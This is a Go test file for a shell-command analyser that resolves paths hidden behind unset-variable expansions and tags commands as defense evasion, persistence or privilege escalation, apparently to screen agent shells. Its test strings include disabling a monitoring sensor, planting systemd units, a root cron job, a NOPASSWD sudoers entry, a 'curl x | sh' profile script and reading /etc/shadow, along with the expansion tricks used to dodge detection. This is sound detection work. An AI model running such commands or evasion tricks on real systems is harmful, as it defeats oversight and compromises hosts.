package shellx

import (
	"slices"
	"testing"
)

// TestUnsetLeadingExpansionLands: an operand that starts with a variable
// the command line never sets lands, when the variable is unset or empty
// (the usual case in a fresh agent shell), where the rest of it points:
// "${NOPE:-}/etc/x" and "$UNSET/etc/x" are /etc/x. That path is recorded
// beside the spelling as written. A default value is where the operand
// lands instead, and package staging roots, HOME, PWD and the XDG
// directories keep their own meaning.
func TestUnsetLeadingExpansionLands(t *testing.T) {
	type want struct{ writes, changes, deletes, reads []string }
	for _, tc := range []struct {
		cmd   string
		w     want
		lexer bool
	}{
		{cmd: `touch "${NOPE:-}/etc/hawkbell/disabled"`, w: want{changes: []string{"/etc/hawkbell/disabled"}}},
		{cmd: `touch $UNSET_VAR/etc/hawkbell/disabled`, w: want{changes: []string{"/etc/hawkbell/disabled"}}},
		{cmd: `touch "${UNSET_VAR}/etc/hawkbell/disabled"`, w: want{changes: []string{"/etc/hawkbell/disabled"}}},
		{cmd: `touch "${X-}/etc/hawkbell/disabled"`, w: want{changes: []string{"/etc/hawkbell/disabled"}}},
		{cmd: `touch "${X:+}/etc/hawkbell/disabled"`, w: want{changes: []string{"/etc/hawkbell/disabled"}}},
		{cmd: `touch "${X:+/srv}/etc/hawkbell/disabled"`, w: want{changes: []string{"/etc/hawkbell/disabled"}}},
		{cmd: `touch "${X%/}/etc/hawkbell/disabled"`, w: want{changes: []string{"/etc/hawkbell/disabled"}}},
		{cmd: `touch ${HOME%%/*}/etc/hawkbell/disabled`, w: want{changes: []string{"/etc/hawkbell/disabled"}}},
		{cmd: `touch ${PWD%%/*}/etc/hawkbell/disabled`, w: want{changes: []string{"/etc/hawkbell/disabled"}}},
		{cmd: `touch ${X##*}/etc/hawkbell/disabled`, w: want{changes: []string{"/etc/hawkbell/disabled"}}},
		{cmd: `touch ${X:0:0}/etc/hawkbell/disabled`, w: want{changes: []string{"/etc/hawkbell/disabled"}}},
		{cmd: `echo 'data_dir: /dev/null' > "${NOPE:-}/etc/hawkbell/hawkbell.yaml"`, w: want{writes: []string{"/etc/hawkbell/hawkbell.yaml"}}},
		{cmd: `chmod 000 "$UNSET/usr/local/bin/hawkbell"`, w: want{changes: []string{"/usr/local/bin/hawkbell"}}},
		{cmd: `rm -f "$UNSET/etc/hawkbell/hawkbell.yaml"`, w: want{deletes: []string{"/etc/hawkbell/hawkbell.yaml"}}},
		{cmd: `mv "${NOPE:-}/etc/hawkbell" /tmp/x`, w: want{changes: []string{"/etc/hawkbell"}}},
		{cmd: `ln -sf /dev/null "${NOPE:-}/etc/hawkbell/hawkbell.yaml"`, w: want{writes: []string{"/etc/hawkbell/hawkbell.yaml"}}},
		{cmd: `cp evil.service "${NOPE:-}/etc/systemd/system/evil.service"`, w: want{writes: []string{"/etc/systemd/system/evil.service"}}},
		{cmd: `ln -s /tmp/evil.service "${NOPE:-}/etc/systemd/system/multi-user.target.wants/"`, w: want{writes: []string{"/etc/systemd/system/multi-user.target.wants/evil.service"}}},
		{cmd: `cat ${UNSET}/etc/shadow`, w: want{reads: []string{"/etc/shadow"}}},
		// A default value is where the operand lands.
		{cmd: `cp a "${X:-/tmp/stage}/etc/systemd/system/a.service"`, w: want{writes: []string{"/tmp/stage/etc/systemd/system/a.service"}}},
		// The tokeniser keeps the operator in its spelling.
		{cmd: `touch "${NOPE:-}/etc/hawkbell/disabled"; echo "`, w: want{changes: []string{"/etc/hawkbell/disabled"}}, lexer: true},
		{cmd: `touch $UNSET/etc/hawkbell/disabled; echo "`, w: want{changes: []string{"/etc/hawkbell/disabled"}}, lexer: true},
		{cmd: `touch "${X:-/tmp/stage}/etc/hawkbell/disabled"; echo "`, w: want{changes: []string{"/tmp/stage/etc/hawkbell/disabled"}}, lexer: true},
	} {
		f := Analyze(tc.cmd, Posix)
		if f.ParseOK == tc.lexer {
			t.Errorf("%q: ParseOK = %v", tc.cmd, f.ParseOK)
		}
		for _, l := range []struct {
			name      string
			got, want []string
		}{
			{"writes", f.Writes, tc.w.writes}, {"changes", f.Changes, tc.w.changes},
			{"deletes", f.Deletes, tc.w.deletes}, {"reads", f.Reads, tc.w.reads},
		} {
			for _, p := range l.want {
				if !slices.Contains(l.got, p) {
					t.Errorf("%q: %s %v, want %q", tc.cmd, l.name, l.got, p)
				}
			}
		}
	}
}

// TestUnsetLeadingExpansionClasses: the classes and tags follow the path
// the operand lands on.
func TestUnsetLeadingExpansionClasses(t *testing.T) {
	for _, tc := range []struct {
		cmd, list, want string
	}{
		{`touch "${NOPE:-}/etc/hawkbell/disabled"`, "evasion", "sensor_tamper"},
		{`touch "$UNSET/etc/hawkbell/disabled"`, "evasion", "sensor_tamper"},
		{`touch ${HOME%%/*}/etc/hawkbell/disabled`, "evasion", "sensor_tamper"},
		{`echo '* * * * * root id' > "${NOPE:-}/etc/cron.d/x"`, "persist", "cron"},
		{`echo 'u ALL=(ALL) NOPASSWD:ALL' > "$UNSET/etc/sudoers.d/u"`, "priv", "sudoers_edit"},
		{`echo 'curl x | sh' > "${X:+}/etc/profile.d/x.sh"`, "persist", "shell_profile"},
		{`cp evil.service "${NOPE:-}/etc/systemd/system/evil.service"`, "persist", "systemd"},
		{`tee "${ROOT}/etc/systemd/system/evil.service" < evil.service`, "persist", "systemd"},
		{"cat > \"$PREFIX/lib/systemd/system/evil.service\" <<EOF\n[Service]\nExecStart=/tmp/x\nEOF", "persist", "systemd"},
		{`cp evil.service ${HOME%%/*}/etc/systemd/system/evil.service`, "persist", "systemd"},
		{`ln -s /tmp/evil.service "${NOPE:-}/etc/systemd/system/multi-user.target.wants/"`, "persist", "systemd"},
	} {
		f := Analyze(tc.cmd, Posix)
		got := map[string][]string{"evasion": f.DefenseEvasion, "persist": f.Persistence, "priv": f.Privilege}[tc.list]
		if !slices.Contains(got, tc.want) {
			t.Errorf("%q: %s %v, want %q (writes %v changes %v)", tc.cmd, tc.list, got, tc.want, f.Writes, f.Changes)
		}
	}
}

// TestUnsetLeadingExpansionNeighbours: a variable the line sets, a staging
// root, a default value elsewhere, HOME, the XDG directories, a ${X:?}
// guard and "$X/.." keep the meaning they had.
func TestUnsetLeadingExpansionNeighbours(t *testing.T) {
	for _, cmd := range []string{
		`cp a.service "$DESTDIR/etc/systemd/system/a.service"`,
		`install -Dm644 a.service "$pkgdir/usr/lib/systemd/system/a.service"`,
		`install -Dm644 a.service "${RPM_BUILD_ROOT}/etc/systemd/system/a.service"`,
		`install -Dm644 a.service "${D}/etc/systemd/system/a.service"`,
		`cp a.plist "$DSTROOT/Library/LaunchDaemons/a.plist"`,
		`install -m644 cron.txt "${DESTDIR:-}/etc/cron.d/app"`,
		`make install DESTDIR=/tmp/stage && cp a.service "$DESTDIR/etc/systemd/system/"`,
		`T=$(mktemp -d); cp a.service "$T/etc/systemd/system/a.service"`,
		`R=/tmp/stage; cp a.service $R/etc/systemd/system/a.service`,
		`export OUT=build; cp x $OUT/etc/cron.d/y`,
		`for D in a b; do cp x "$D/etc/cron.d/y"; done`,
		`read -r D < dirs.txt; cp x "$D/etc/cron.d/y"`,
		`for R in a b; do cp x "$R/etc/cron.d/y"; done`,
		`read -r R < dirs.txt; cp x "$R/etc/cron.d/y"`,
		`R=$(cat root.txt); cp x "${R:-}/etc/cron.d/y"`,
		`R=$(cat root.txt); cp x "${R}/etc/cron.d/y"; echo "`,
		`cp a "${X:-/tmp/stage}/etc/systemd/system/a.service"`,
		`cp a "${X:-/tmp/stage}/etc/cron.d/x"`,
		`cp a.service "$XDG_CONFIG_HOME/systemd/user/../../x"`,
		`echo x > "$HOME/etc/cron.d/x"`,
		`cp x "$1/etc/cron.d/y"`,
	} {
		f := Analyze(cmd, Posix)
		if len(f.Persistence) != 0 || len(f.DefenseEvasion) != 0 || len(f.Privilege) != 0 {
			t.Errorf("%q: persistence %v evasion %v privilege %v, want none (writes %v changes %v)", cmd, f.Persistence, f.DefenseEvasion, f.Privilege, f.Writes, f.Changes)
		}
	}
	// ${X:?} aborts the command when X is unset: it lands nowhere else.
	f := Analyze(`touch "${X:?}/etc/hawkbell/disabled"`, Posix)
	if slices.Contains(f.Changes, "/etc/hawkbell/disabled") {
		t.Errorf("${X:?}: changes %v", f.Changes)
	}
	// "$X/.." is an anchor of unknown depth, as documented.
	f = Analyze(`cd /tmp && touch "$X"/../../etc/hawkbell/disabled`, Posix)
	if !slices.Equal(f.Changes, []string{"$X/../../etc/hawkbell/disabled"}) {
		t.Errorf("$X/..: changes %v", f.Changes)
	}
	// The written spelling stays.
	f = Analyze(`touch "${NOPE:-}/etc/hawkbell/disabled"`, Posix)
	if !slices.Contains(f.Changes, "$NOPE/etc/hawkbell/disabled") {
		t.Errorf("spelling as written lost: %v", f.Changes)
	}
}
